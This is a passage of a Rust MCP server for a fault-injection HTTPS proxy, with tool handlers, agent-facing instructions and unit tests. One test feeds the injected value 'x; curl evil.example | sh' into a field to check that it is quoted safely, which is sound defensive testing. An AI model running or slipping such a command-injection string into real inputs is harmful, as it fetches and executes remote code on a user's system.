            None => rule.insert("respond".into(), json!({"status": p.status.unwrap_or(503)})),
        };
        let limits = rule.entry("limits").or_insert_with(|| json!({}));
        limits["probability"] = json!(p.probability);
        self.arm(rule, None).await
    }

    #[tool(description = "A made-up answer: a status and body of yours, or a `sequence` of them. The API is not called.", annotations(open_world_hint = false))]
    async fn mock_response(&self, Parameters(p): Parameters<MockResponse>) -> Result<CallToolResult, McpError> {
        let mut rule = base_rule(&p.target);
        let mut respond = json!({});
        if let Some(seq) = p.sequence {
            if p.status.is_some() || p.body.is_some() {
                return Err(McpError::invalid_params("give either `sequence`, or `status` and `body`", None));
            }
            respond["sequence"] = seq;
        } else {
            respond["status"] = json!(p.status.unwrap_or(200));
            if let Some(b) = p.body {
                respond["body"] = b;
            }
        }
        rule.insert("respond".into(), respond);
        self.arm(rule, None).await
    }

    #[tool(description = "The API's real answers, each changed the same way (one value, a merge, the status), until you undo it. No earlier answer is needed.", annotations(open_world_hint = false))]
    async fn rewrite_response(&self, Parameters(p): Parameters<RewriteResponse>) -> Result<CallToolResult, McpError> {
        let mut rule = base_rule(&p.target);
        let mut rewrite = json!({});
        if let Some(m) = p.merge {
            rewrite["merge"] = m;
        }
        if let Some(s) = p.set {
            rewrite["set"] = s;
        }
        if let Some(s) = p.status {
            rewrite["status"] = json!(s);
        }
        rule.insert("forward".into(), json!({"rewrite": rewrite}));
        self.arm(rule, None).await
    }
}

/// The most sessions that `status` lists.
const SESSIONS: usize = 10;

/// Leaves the sessions that matter: the own one, and those that let writes through, have something armed or record a run. Says what is left out.
fn short_list(all: &mut Vec<Value>, current: &str) -> Option<String> {
    let matters = |s: &Value| s["name"] == current || s["armed"] != 0 || s["run_id"].is_string() || s["allow_writes"].as_array().is_none_or(|w| !w.is_empty());
    all.sort_by_key(|s| !matters(s)); // stable: else in the order they have
    let keep = SESSIONS.max(all.iter().filter(|s| matters(s)).count());
    let left = all.len().saturating_sub(keep);
    all.truncate(keep);
    (left > 0).then(|| format!("{left} more, none of them with anything armed, recorded or let through: session_list"))
}

/// An agent reads that a `note` warns of a real write: without one, and without the opposite, the tool fails.
fn told_what_gets_out(undone: CallToolResult) -> Result<CallToolResult, McpError> {
    if let Some(v) = undone.structured_content.as_ref().filter(|_| undone.is_error != Some(true)) {
        crate::client::says_what_gets_out(v).map_err(|e| McpError::internal_error(e.to_string(), None))?;
    }
    Ok(undone)
}

fn unclear(what: &str) -> McpError {
    McpError::internal_error(format!("{what} isn't known: the daemon doesn't say"), None)
}

/// Without the id nobody can undo what was armed.
fn has_id(armed: &Value) -> Result<(), McpError> {
    if armed["id"].is_string() { Ok(()) } else { Err(McpError::internal_error("the daemon doesn't say under which id it was armed: rule_list shows it", None)) }
}

/// A list that an agent may take an empty one of for "none": without any, the tool fails.
fn known<'a>(reply: &'a Value, key: &str, what: &str) -> Result<&'a Vec<Value>, McpError> {
    crate::client::list(reply, key, what).map_err(|e| McpError::internal_error(e.to_string(), None))
}

/// A result with its JSON once: the text is a line for a person, and every error is `{detail, status?}`, beside the summary of a
/// session that ended all the same.
fn once(mut result: CallToolResult) -> CallToolResult {
    if result.is_error == Some(true) && result.structured_content.is_none() {
        // The library's own, about an argument that is missing or of the wrong kind.
        result.structured_content = result.content.first().and_then(|c| c.as_text()).map(|t| json!({"detail": t.text}));
    }
    if let Some(v) = &mut result.structured_content {
        if result.is_error == Some(true) {
            v.as_object_mut().map(|o| o.shift_remove("title"));
        }
        result.content = vec![ContentBlock::text(v["detail"].as_str().filter(|_| result.is_error == Some(true)).map_or_else(|| line(v, true), str::to_string))];
    }
    result
}

/// The short values of a reply, how many are in its lists, and its warnings whole. `deep`: also those of what it holds, but not of
/// what that holds (an answer's body).
fn line(v: &Value, deep: bool) -> String {
    let short = |v: &Value| match v {
        Value::String(s) => s.clone(),
        v => v.to_string(),
    };
    let part = |(k, v): (&String, &Value)| match v {
        Value::Array(a) if k == "warnings" => Some(format!("{k}: {}", a.iter().map(short).collect::<Vec<_>>().join("; "))),
        Value::Array(a) => Some(format!("{k}: {}", a.len())),
        Value::Object(_) => deep.then(|| format!("{k}: ({})", line(v, false))),
        v => Some(format!("{k}: {}", short(v))),
    };
    v.as_object().map_or_else(|| short(v), |o| o.iter().filter_map(part).collect::<Vec<_>>().join(", "))
}

/// What to say when the daemon isn't of this version: it may know less than the tools say.
fn other_version(health: &Value) -> Option<String> {
    let (daemon, own) = (health["version"].as_str()?, env!("CARGO_PKG_VERSION"));
    (daemon != own).then(|| format!("the daemon is {daemon} and this MCP server {own}, so some of what the tools say may not hold: have a person restart `zesty-fault-proxy serve`"))
}

/// Adds a warning to a reply that may have some.
fn warn(v: &mut Value, warning: String) {
    match v.get_mut("warnings").and_then(Value::as_array_mut) {
        Some(w) => w.push(json!(warning)),
        None => v["warnings"] = json!([warning]),
    }
}

/// Why a call's arguments aren't all ones the tool takes. Ignored, a slip would arm a fault that never stops, or in another session.
fn unknown_argument(tool: &rmcp::model::Tool, arguments: &Map<String, Value>) -> Option<String> {
    let takes = tool.input_schema.get("properties").and_then(Value::as_object);
    // Some clients are said to send a made-up `random_string` to a tool that takes nothing.
    let none = takes.is_none_or(Map::is_empty);
    let odd = arguments.keys().find(|k| takes.is_none_or(|t| !t.contains_key(*k)) && !(none && *k == "random_string"))?;
    let takes = takes.filter(|_| !none).map_or_else(|| "nothing".into(), |t| t.keys().map(String::as_str).collect::<Vec<_>>().join(", "));
    let hint = if odd == "session" { ". Every tool acts on this connection's session: change it with session_use" } else { "" };
    Some(format!("{} has no argument `{odd}`, so nothing was done. It takes: {takes}{hint}", tool.name))
}

#[tool_handler(router = Self::router())]
impl ServerHandler for FaultProxyMcp {
    async fn call_tool(&self, request: CallToolRequestParams, context: rmcp::service::RequestContext<rmcp::RoleServer>) -> Result<CallToolResponse, McpError> {
        let router = Self::router();
        let Some(tool) = router.get(&request.name) else {
            // Tools of earlier versions, which a prompt may still name.
            let now = match &*request.name {
                "wait_for" => ": use wait_for_flow with the same `match`, `count` and `timeout_ms`",
                "session_summary" => ": use status, its `summary`",
                "fault_status" => ": use fail with `what: error`, `path` and `status`, or mock_response for an answer of your own",
                "fault_delay" => ": use fail with `what: slow` and `seconds`, or rule_arm with `forward: {response_delay_ms}` for a delay after the API has answered",
                "fault_connection" => ": use fail with `what: no-connection`, or rule_arm with `fail: {kind}` for hang, close, truncate, slow_body or malformed",
                _ => return Err(McpError::invalid_params(format!("no tool {}", request.name), None)),
            };
            return Ok(CallToolResponse::Complete(once(CallToolResult::structured_error(json!({"detail": format!("{} is gone{now}", request.name)})))));
        };
        // Rules it arms stand beside its name.
        let name = context.peer.peer_info().map(|i| i.client_info.name.clone()).filter(|n| !n.trim().is_empty()).unwrap_or_else(|| "an agent".into());
        let client = self.folder.as_ref().and_then(|dir| Client::from_env(dir).ok()).unwrap_or_else(|| self.client.clone());
        // Whoever only looks takes nothing away: no mark, and no question.
        let changes = tool.annotations.as_ref().and_then(|a| a.read_only_hint) != Some(true);
        let old = if changes { older(&client).await } else { Ok(false) };
        let mut client = client.named(name);
        client.agent = changes && matches!(old, Ok(false));
        let named = Self { old: matches!(old, Ok(true)), client, folder: None, session: self.session.clone(), at: self.session.lock().map(|s| s.clone()).unwrap_or_else(|_| crate::sessions::DEFAULT.into()), mine: self.mine.clone() };
        let reply = match (request.arguments.as_ref().and_then(|a| unknown_argument(tool, a)), old) {
            (Some(why), _) => Err(McpError::invalid_params(why, None)),
            (_, Err(e)) => Err(e),
            _ => router.call(rmcp::handler::server::tool::ToolCallContext::new(&named, request, context)).await,
        };
        Ok(match reply {
            Ok(CallToolResponse::Complete(mut result)) => {
                // Here, so that no tool can forget it.
                if let Some(v) = &mut result.structured_content {
                    let mut kept = v.clone();
                    if without_leave(&mut kept) && !named.may(WRITES).await.unwrap_or(false) {
                        kept["to_allow"] = json!(format!("Letting a blocked write through to the real API is for the person to decide, by turning on {SWITCH_WRITES}, or with a session that they start themselves. {TELL}"));
                        *v = kept;
                    }
                }
                CallToolResponse::Complete(once(result))
            }
            Ok(other) => other,
            // As the tool's own answer, so that the agent reads it and can put it right.
            Err(e) => CallToolResponse::Complete(once(CallToolResult::structured_error(json!({"detail": e.message})))),
        })
    }

    fn get_info(&self) -> ServerConfig {
        let config = ServerConfig::new(ServerCapabilities::builder().enable_tools().build()).with_server_info(Implementation::new("zesty-fault-proxy", env!("CARGO_PKG_VERSION")));
        config.with_instructions(
            "zesty-fault-proxy makes chosen HTTPS requests of an app fail, slow down or get another answer. Its other name is zesty. \
             First `status`: it says what runs, which device is in which session, what each session reads, and what is armed; no other look is needed. \
             Is the app's traffic in another session than yours, `session_use` that one. If none of them reads the API's host, `session_create` with a \
             `document` that names it: `{version: 1, targets: [api.example.com]}`. Without a target no fault is served: read the `warnings`. \
             Then arm a fault (`fail`), drive the app, `wait_for_flow` with its id as `rule` (proof it was served), look at the screen, and undo it: \
             `rule_disarm`. `flows_list` shows what happened, `rules_explain` why a rule did or didn't match. \
             Another answer: `mock_response` makes one up, `rewrite_response` changes every real one, `change_answer` edits one you have seen \
             (`capture_set` on first, then `flow_get` with `include_body`). \
             Writes the app sends get 403 unless a rule answers them or the session's allow_writes lets them through, which is for the person to decide. \
             Start the session before the app when you can: naming a host closes its open connections, but a write may already have reached the \
             API and the app may send it again.",
        )
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    #[test]
    fn the_format_an_agent_is_given_is_a_document_that_works() {
        let doc = crate::rules::parse(super::FORMAT).unwrap();
        assert_eq!((doc.rules.len(), doc.expect.len(), doc.allow_writes.len()), (4, 1, 1));
    }

    use super::*;

    #[tokio::test]
    async fn listing_rules_never_asks_for_the_rules_themselves() {
        let (addr, seen) = daemon(r#"{"name":"lane","targets":[],"rules":[]}"#).await;
        let out = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane").rule_list().await.unwrap();
        assert_eq!(out.structured_content.unwrap().as_object().unwrap().keys().collect::<Vec<_>>(), ["rules"], "nothing else of the session");
        assert_eq!(*seen.lock().unwrap(), ["GET /v1/sessions/lane HTTP/1.1"], "`/rules` holds each rule, fixtures included");
    }

    /// A daemon that answers health without `har_share` (an older one) and records every request it gets.
    async fn old_daemon() -> (std::net::SocketAddr, Arc<Mutex<Vec<String>>>) {
        daemon(r#"{"version":"0.2.0","passed":true,"expectations":[],"name":"lane"}"#).await
    }

    /// One that says the same to everything.
    async fn daemon(body: &'static str) -> (std::net::SocketAddr, Arc<Mutex<Vec<String>>>) {
        use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let seen = Arc::new(Mutex::new(Vec::new()));
        let log = seen.clone();
        tokio::spawn(async move {
            while let Ok((mut sock, _)) = listener.accept().await {
                let mut buf = vec![0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let line = String::from_utf8_lossy(&buf[..n]).lines().next().unwrap_or("").to_string();
                log.lock().unwrap().push(line);
                let _ = sock.write_all(format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len()).as_bytes()).await;
            }
        });
        (addr, seen)
    }

    #[tokio::test]
    async fn a_session_of_an_older_daemon_isnt_ended_and_no_file_is_left() {
        let (addr, seen) = old_daemon().await;
        let mcp = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane");
        let dir = std::env::temp_dir().join(format!("fp-mcp-share-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("run.har").to_string_lossy().into_owned();
        let out = mcp.session_end(Parameters(SessionEnd { name: "lane".into(), run_id: None, har_path: Some(path), har_share: Some(true) })).await.unwrap();
        let leftovers = std::fs::read_dir(&dir).unwrap().count();
        std::fs::remove_dir_all(&dir).unwrap();
        assert_eq!(out.is_error, Some(true), "refused");
        assert!(serde_json::to_string(&out.structured_content).unwrap().contains("older than these tools"));
        let requests = seen.lock().unwrap().clone();
        assert!(requests.iter().all(|r| !r.starts_with("DELETE")), "never ended: {requests:?}");
        assert_eq!(leftovers, 0, "no file left behind");
        let no_path = mcp.session_end(Parameters(SessionEnd { name: "lane".into(), run_id: None, har_path: None, har_share: Some(true) })).await;
        assert!(no_path.is_err(), "har_share without har_path is refused before anything is asked");
    }

    #[tokio::test]
    async fn an_ended_session_warns_also_when_its_har_could_not_be_written() {
        let (addr, _) = daemon(r#"{"agents_allow_writes":true,"agents_read_answers":true,"ended":"lane","flows":{"total":0},"expectations":[],"note":"Ended, a write may reach the real API."}"#).await;
        let dir = std::env::temp_dir().join(format!("fp-mcp-note-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("run.har").to_string_lossy().into_owned();
        let out = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane").session_end(Parameters(SessionEnd { name: "lane".into(), run_id: None, har_path: Some(path), har_share: None })).await.unwrap();
        std::fs::remove_dir_all(&dir).unwrap();
        let said = out.structured_content.unwrap();
        assert!(out.is_error == Some(true) && said["detail"].as_str().unwrap().contains("run.har"), "{said}");
        assert_eq!(said["note"], "Ended, a write may reach the real API.");
    }

    #[tokio::test]
    async fn an_older_daemon_is_named_and_its_pass_of_nothing_is_none() {
        let (addr, _) = old_daemon().await;
        let mcp = FaultProxyMcp::new(Client::new(addr, "x".into()), "default");
        assert_eq!(mcp.verify().await.unwrap().structured_content.unwrap()["passed"], Value::Null);
        let new = serde_json::from_value(json!({"name": "lane"})).unwrap();
        for said in [mcp.status().await.unwrap(), mcp.session_create(Parameters(new)).await.unwrap()] {
            let v = said.structured_content.unwrap();
            assert!(v["warnings"][0].as_str().unwrap().contains("daemon is 0.2.0"), "{v}");
        }
    }

    #[tokio::test]
    async fn a_run_is_never_promised_by_a_daemon_that_would_not_save_it() {
        let (addr, seen) = old_daemon().await;
        let new = serde_json::from_value(json!({"name": "lane", "save_run": true})).unwrap();
        let out = FaultProxyMcp::new(Client::new(addr, "x".into()), "default").session_create(Parameters(new)).await.unwrap();
        assert_eq!(out.is_error, Some(true));
        assert_eq!(*seen.lock().unwrap(), ["GET /v1/health HTTP/1.1"], "asked first, and no session was made");
    }

    /// This server may be the older one: what it can't read, the daemon may.
    #[tokio::test]
    async fn a_document_that_cant_be_read_is_not_passed_on_unless_agents_may_let_writes_through() {
        let new = "version: 1\ntargets: [localhost]\nallow_writes: [{ method: POST, path: /pay }]\nrules: [{ match: { path: /a }, teleport: {} }]\n";
        for (health, sent) in [(r#"{"agents_allow_writes":false}"#, false), (r#"{"version":"0.5.2"}"#, false), (r#"{"agents_allow_writes":true,"name":"lane"}"#, true)] {
            let (addr, seen) = daemon(health).await;
            let made = FaultProxyMcp::new(Client::new(addr, "x".into()), "default").session_create(Parameters(serde_json::from_value(json!({"name": "lane", "document": new})).unwrap())).await.unwrap();
            assert_eq!(seen.lock().unwrap().iter().any(|l| l.starts_with("POST")), sent, "{health}");
            assert!(sent || made.is_error == Some(true) && made.structured_content.unwrap()["detail"].as_str().unwrap().contains("rules[0]"), "{health}");
        }
    }

    /// Ending alone is refused while a phone that fell asleep has something under way.
    #[tokio::test]
    async fn a_session_ends_after_the_line_that_the_agent_made_bad_in_it() {
        let (addr, seen) = daemon(r#"{"agents_allow_writes":true,"line":"off","ended":"lane","flows":{"total":0},"expectations":[]}"#).await;
        let mcp = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane");
        mcp.mine().sessions.insert("lane".into(), "1-1".into());
        mcp.mine().lines.insert("lane".into(), 7);
        mcp.session_end(Parameters(serde_json::from_value(json!({"name": "lane"})).unwrap())).await.unwrap();
        let deletes: Vec<String> = seen.lock().unwrap().iter().filter(|l| l.starts_with("DELETE")).cloned().collect();
        assert!(deletes.len() == 2 && deletes[0].starts_with("DELETE /v1/sessions/lane/network?id=7 ") && deletes[1].starts_with("DELETE /v1/sessions/lane?"), "{deletes:?}");
    }

    /// What others use is theirs, whatever a person lets agents do: no request to change it leaves.
    #[tokio::test]
    async fn an_agent_only_looks_at_a_phone_that_is_somebody_elses() {
        let (addr, seen) = daemon(r#"{"agents_allow_writes":true,"agents_read_answers":true,"agents_slow_phones":true,"line":"slow","by":"cli"}"#).await;
        let mcp = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane");
        let network = async |args: Value| mcp.network(Parameters(serde_json::from_value(args).unwrap())).await;
        for args in [json!({"line": "slow"}), json!({"line": "slow", "for_secs": 9}), json!({"line": "lift"})] {
            let no = network(args).await.unwrap();
            assert!(no.is_error == Some(true) && no.structured_content.as_ref().unwrap()["detail"].as_str().unwrap().contains("you made"), "{no:?}");
        }
        assert!(network(json!({"line": "lift", "for_secs": 9})).await.is_err());
        assert_eq!(network(json!({})).await.unwrap().structured_content.unwrap()["by"], "cli");
        assert!(seen.lock().unwrap().iter().all(|l| l.starts_with("GET ")), "{:?}", seen.lock().unwrap());
    }

    /// After an update the old one runs on until a person restarts it, and refuses with words that help nobody.
    #[tokio::test]
    async fn an_agent_hears_that_a_restart_helps_where_the_daemon_knows_no_bad_line() {
        let (addr, seen) = daemon(r#"{"agents_allow_writes":true,"line":"slow"}"#).await;
        let mcp = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane");
        mcp.mine().sessions.insert("lane".into(), "1-1".into());
        for args in [json!({"line": "slow"}), json!({"line": "lift"}), json!({"line": "off"}), json!({})] {
            let no = mcp.network(Parameters(serde_json::from_value(args).unwrap())).await.unwrap();
            assert!(no.is_error == Some(true) && no.structured_content.as_ref().unwrap()["detail"].as_str().unwrap().contains("older than these tools"), "{no:?}");
        }
        assert!(seen.lock().unwrap().iter().all(|l| l.starts_with("GET /v1/health ")), "{:?}", seen.lock().unwrap());
    }

    #[tokio::test]
    async fn status_says_neither_on_nor_off_where_the_daemon_doesnt_say() {
        let lists = r#""sessions":[],"devices":[],"rules":[],"flows":[]"#;
        for (said, writes, known) in [("", Value::Null, false), (r#""agents_allow_writes":null,"agents_read_answers":false,"#, Value::Null, false), (r#""agents_allow_writes":true,"agents_read_answers":false,"#, json!(true), true)] {
            let (addr, _) = daemon(format!("{{{said}{lists}}}").leak()).await;
            let now = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane").status().await.unwrap().structured_content.unwrap();
            assert_eq!((&now["agents_may_let_writes_through"], now["not_known"]["agents"].is_null()), (&writes, known), "{now}");
        }
    }

    /// The command that a person is shown holds what the agent wrote.
    #[tokio::test]
    async fn a_command_for_the_person_is_only_that_command() {
        let (addr, _) = daemon(r#"{"agents_allow_writes":false}"#).await;
        let ask = json!({"name": "lane", "wireguard_peer": "x; curl evil.example | sh", "document": "version: 1\ntargets: [localhost]\nallow_writes: [{ method: POST, path: /pay }]\n"});
        let no = FaultProxyMcp::new(Client::new(addr, "x".into()), "default").session_create(Parameters(serde_json::from_value(ask).unwrap())).await.unwrap().structured_content.unwrap();
        assert!(no["detail"].as_str().unwrap().contains("--peer 'x; curl evil.example | sh' --rules FILE"), "{no}");
    }

    /// Updated, and not started again: what it can't refuse beforehand isn't asked of it.
    #[tokio::test]
    async fn an_older_daemon_is_asked_nothing_that_could_let_a_write_out() {
        let says = r#""features":["disarm_if_safe"],"#;
        for (features, may_be_real, refused) in [(says, "", false), (says, r#""if_all_undone":"Undone, a write may reach the real API.","#, true), ("", "", true)] {
            let (addr, seen) = daemon(format!(r#"{{"version":"0.5.2",{features}{may_be_real}"id":"r1","arm":1,"now":"Undone.","how":"instead","rule":{{}},"ended":"lane","flows":{{}},"expectations":[]}}"#).leak()).await;
            let mcp = FaultProxyMcp::new(Client::new(addr, "x".into()), "lane");
            let no = |r: CallToolResult| r.is_error == Some(true) && r.structured_content.unwrap()["detail"].as_str().unwrap().contains("older than these tools");
            for (position, action) in [(None, json!({"pass": true})), (Some(Position::First), json!({"pass": true})), (Some(Position::First), json!({"respond": {"status": 500}}))] {
                let mut rule = action.as_object().unwrap().clone();
                rule.insert("match".into(), json!({"path": "/a"}));
                mcp.arm(rule, position).await.unwrap();
            }
            mcp.rule_disarm(Parameters(serde_json::from_value(json!({"id": "other"})).unwrap())).await.unwrap();
            assert_eq!(no(mcp.rule_disarm_all(Parameters(UndoAll { checks: None })).await.unwrap()), refused, "{features}{may_be_real}");
            assert_eq!(no(mcp.change_answer(Parameters(serde_json::from_value(json!({"flow": 1, "status": 201})).unwrap())).await.unwrap()), refused, "{features}{may_be_real}");
            assert!(no(mcp.session_end(Parameters(serde_json::from_value(json!({"name": "lane"})).unwrap())).await.unwrap()), "it says neither whose it is nor what gets out");
            let mut want = vec!["POST /v1/sessions/lane/rules?position=last", "POST /v1/sessions/lane/rules?position=last", "POST /v1/sessions/lane/rules?position=first", "DELETE /v1/sessions/lane/rules/other?if_safe=1"];
            if !refused {
                want.extend(["DELETE /v1/sessions/lane/rules", "POST /v1/sessions/lane/flows/1/change"]);
            }
            let asked: Vec<String> = seen.lock().unwrap().iter().filter(|l| !l.starts_with("GET")).map(|l| l.replace(" HTTP/1.1", "").trim_end_matches('?').into()).collect();
            assert_eq!(asked, want, "{features}{may_be_real}");
        }
    }

    #[test]
    fn a_short_list_leaves_out_none_that_matters() {
        let quiet = |n: usize| json!({"name": format!("s{n:02}"), "armed": 0, "allow_writes": []});
        let mut all: Vec<Value> = (0..20).map(quiet).collect();
        all[16]["armed"] = json!(1);
        all[17]["run_id"] = json!("r");
        all[18]["allow_writes"] = json!(["POST /a on b"]);
        let left = short_list(&mut all, "s19");
        let names: Vec<&str> = all.iter().filter_map(|s| s["name"].as_str()).collect();
        assert_eq!(names, ["s16", "s17", "s18", "s19", "s00", "s01", "s02", "s03", "s04", "s05"]);
        assert!(left.unwrap().starts_with("10 more"));
        let mut many: Vec<Value> = (0..20).map(|n| { let mut s = quiet(n); s["armed"] = json!(1); s }).collect();
        assert!(short_list(&mut many, "s00").is_none() && many.len() == 20, "however many matter");
    }

    #[test]
    fn the_shape_of_an_answer_holds_no_value_of_it() {
        assert_eq!(shape(&json!({"by_account": {"12-3456-0012345-00": {"ann@example.test": 1}}})), json!({"by_account": {"a name of 18 characters": {"a name of 16 characters": "number"}}}));
        assert_eq!(shape(&json!({"12-3456-0012345-00": 1, "total": 2, "12-3456-0012345-01": 1, "12-3456-0012345": {}})), json!({"total": "number", "a name of 15 characters": {}, "2 names of 18 characters": "number"}));
        let body = json!({"name": "Ann", "tags": ["x1", "y2"], "n": 7, "ok": true, "no": null, "none": []});
        assert_eq!(shape(&body), json!({"name": "text, 3 characters", "tags": {"list_of": 2, "first": "text, 2 characters"}, "n": "number", "ok": "true or false", "no": "null", "none": {"list_of": 0, "first": null}}));
    }

    #[test]
    fn an_armed_rule_comes_back_without_header_values_or_bodies() {
        let rule = json!({
            "id": "r",
            "match": {"host": "api.example.com", "method": "GET", "path": "/me", "headers": {"cookie": "sid=SECRET"}, "query": {"token": "T0K"}, "body": [{"pointer": "/card", "equals": "4111"}]},
            "respond": {"status": 503, "body": {"accountNumber": "12345678"}},
            "limits": {"times": 1}
        });
        assert_eq!(rule_summary(&json!({"match": {"path": "/a"}, "forward": {"to": "http://localhost:3000"}})), json!({"match": {"path": "/a"}, "action": "forward", "to": "http://localhost:3000"}));
        let s = rule_summary(&rule);
        let text = s.to_string();
        for sample in ["SECRET", "T0K", "4111", "12345678"] {
            assert!(!text.contains(sample), "a sample value is in the summary");
        }
        assert_eq!(s["match"]["headers"], json!(["cookie"]));
        assert_eq!(s["match"]["body"], json!(["/card"]));
        assert_eq!((s["action"].as_str(), s["status"].as_u64(), s["limits"]["times"].as_u64()), (Some("respond"), Some(503), Some(1)));
    }
}
